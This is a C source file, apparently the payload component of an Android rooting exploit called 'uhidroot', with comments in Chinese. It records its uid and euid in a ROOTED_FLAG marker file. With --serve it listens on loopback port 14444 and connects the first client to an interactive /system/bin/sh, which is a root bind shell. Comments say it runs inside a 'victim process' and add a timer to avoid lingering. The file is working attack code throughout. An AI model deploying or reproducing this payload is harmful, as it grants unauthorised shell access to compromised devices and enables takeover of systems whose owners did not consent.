#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>
#define DEFAULT_MARKER "/data/local/tmp/uhidroot/ROOTED_FLAG"
#define PID_TAIL "/PAYLOAD_PID"

/* flag: 诊断信息；pidf: 独立 pid 文件，late-load 收尾 kill 层的 pid 来源。
 * App 的前置清理会删 ROOTED_FLAG，故 pid 必须放独立文件；该文件由
 * UarCommand 清理链在每次运行前后删除，不会跨运行残留旧 pid。 */
static char flag_path[256] = DEFAULT_MARKER;
static char pidf_path[256] = DEFAULT_MARKER PID_TAIL;

/* 与系统其余部分一致：UHIDROOT_MARKER_PATH 覆盖 ROOTED_FLAG 位置（uar_stage.c 同款）。
 * 注意 env 是完整 flag 文件路径而非目录：pid 文件取其所在目录 + /PAYLOAD_PID。 */
static void resolve_paths(void){
 const char *env=getenv("UHIDROOT_MARKER_PATH");
 if(!env || !*env || strlen(env)>=sizeof(flag_path)) return;
 snprintf(flag_path,sizeof(flag_path),"%s",env);
 char *cut=strrchr(flag_path,'/');
 if(cut==flag_path) return;              /* 根目录下的 flag：保持默认 pidf 不变 */
 if(cut) snprintf(pidf_path,sizeof(pidf_path),"%.*s" PID_TAIL,(int)(cut-flag_path),flag_path);
}
static void write_marker(void){
 int fd=open(flag_path,O_WRONLY|O_CREAT|O_TRUNC,0666);
 if(fd>=0){char b[512];int n=snprintf(b,sizeof(b),"uid=%d euid=%d\n",getuid(),geteuid());write(fd,b,n);close(fd);chmod(flag_path,0666);}
 char pidb[64];
 int pn=snprintf(pidb,sizeof(pidb),"%d\n",(int)getpid());
 int pf=open(pidf_path,O_WRONLY|O_CREAT|O_TRUNC,0600);
 if(pf>=0){write(pf,pidb,(size_t)pn);close(pf);}
}
static void append_flag(const char*text){
 int fd=open(flag_path,O_WRONLY|O_APPEND); if(fd>=0){write(fd,text,strlen(text));close(fd);} }
int main(int argc,char**argv){
 /* 入口即 alarm：无论后续走哪个分支（含 accept 前死亡），10 分钟内必退出，
  * 不在受害进程里留下任何形式的驻留。 */
 signal(SIGALRM,SIG_DFL);
 alarm(600);
 resolve_paths();
 write_marker();
 int serve=(argc>1 && !strcmp(argv[1],"--serve"));
 if(!serve){
   append_flag("standalone-invocation\n");
   return 0;
 }
 int l=socket(AF_INET,SOCK_STREAM,0); int one=1; setsockopt(l,SOL_SOCKET,SO_REUSEADDR,&one,sizeof(one));
 struct sockaddr_in a={.sin_family=AF_INET,.sin_addr.s_addr=htonl(INADDR_LOOPBACK),.sin_port=htons(14444)};
 if(bind(l,(void*)&a,sizeof(a))==0 && listen(l,8)==0){
   char b[64];
   (void)snprintf(b,sizeof(b),"listen=ok pid=%d\n",getpid());
   append_flag(b);
   /* 单次服务：只处理第一个连接，服务完退出，不再驻留 root shell 监听。
    * tool 每次运行只连一次（tool.c run_root_shell_command），dirtywrap 路径不用 TCP。 */
   int c=accept(l,NULL,NULL);
   if(c<0){close(l);return 0;}
   alarm(0);
   pid_t p=fork();
   if(p==0){alarm(0);dup2(c,0);dup2(c,1);dup2(c,2);close(c);close(l);execl("/system/bin/sh","sh",NULL);_exit(127);}
   close(c);close(l);
   if(p>0){int st;(void)waitpid(p,&st,0);}
   (void)snprintf(b,sizeof(b),"served pid=%d\n",(int)p);
   append_flag(b);
   return 0;
 }
 close(l);
 return 0;
}
